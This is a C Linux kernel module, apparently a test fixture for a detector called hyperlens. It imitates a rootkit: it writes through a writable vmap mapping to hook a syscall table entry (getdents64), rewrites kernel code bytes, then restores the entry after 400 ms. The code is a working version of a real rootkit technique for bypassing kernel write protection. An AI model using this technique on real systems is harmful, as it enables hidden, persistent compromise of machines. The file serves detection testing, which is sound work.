// SPDX-License-Identifier: GPL-2.0
// A kernel module that writes the kernel's sealed memory the way rootkits do, for hyperlens's
// tests (tests/linux.rs): through a fresh writable mapping of the pages, past the kernel's own
// read-only one, it hooks one system call table entry with a function of its own and rewrites
// the first bytes of the kernel's code with what they hold. Then it puts the entry back.
// (Clearing CR0.WP, the other usual way, faults where the CPU has CET on.)
//
// `table` is the address of the entry to hook and `code` of the code to rewrite, both from
// /proc/kallsyms. `seen` is what the entry held right after the hook, and `hook` the
// function's address: equal if the write went through. `held` is what the entry held before.

#include <linux/delay.h>
#include <linux/mm.h>
#include <linux/module.h>
#include <linux/vmalloc.h>

static unsigned long table;
module_param(table, ulong, 0444);
static unsigned long code;
module_param(code, ulong, 0444);
static unsigned long held;
module_param(held, ulong, 0444);
static unsigned long seen;
module_param(seen, ulong, 0444);
static unsigned long hook;
module_param(hook, ulong, 0444);

static long rootkit_getdents64(const void *regs)
{
	return -ENOENT;
}

// Stores `value` at `addr`, in the kernel's image, through a writable mapping of its page.
static int poke(unsigned long addr, unsigned long value)
{
	struct page *page = pfn_to_page(PHYS_PFN(__pa_symbol(addr)));
	void *map = vmap(&page, 1, VM_MAP, PAGE_KERNEL);

	if (!map)
		return -ENOMEM;
	WRITE_ONCE(*(unsigned long *)(map + offset_in_page(addr)), value);
	vunmap(map);
	return 0;
}

static int __init rootkit_init(void)
{
	if (!table || !code || table % 8 || code % 8)
		return -EINVAL;
	hook = (unsigned long)rootkit_getdents64;
	held = READ_ONCE(*(unsigned long *)table);
	if (poke(table, hook))
		return -ENOMEM;
	seen = READ_ONCE(*(unsigned long *)table);
	poke(code, READ_ONCE(*(unsigned long *)code));
	// Long enough for hyperlens to report the hook on its own before it's undone.
	msleep(400);
	return poke(table, held);
}

module_init(rootkit_init);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("hyperlens test: writes sealed kernel memory like a rootkit");
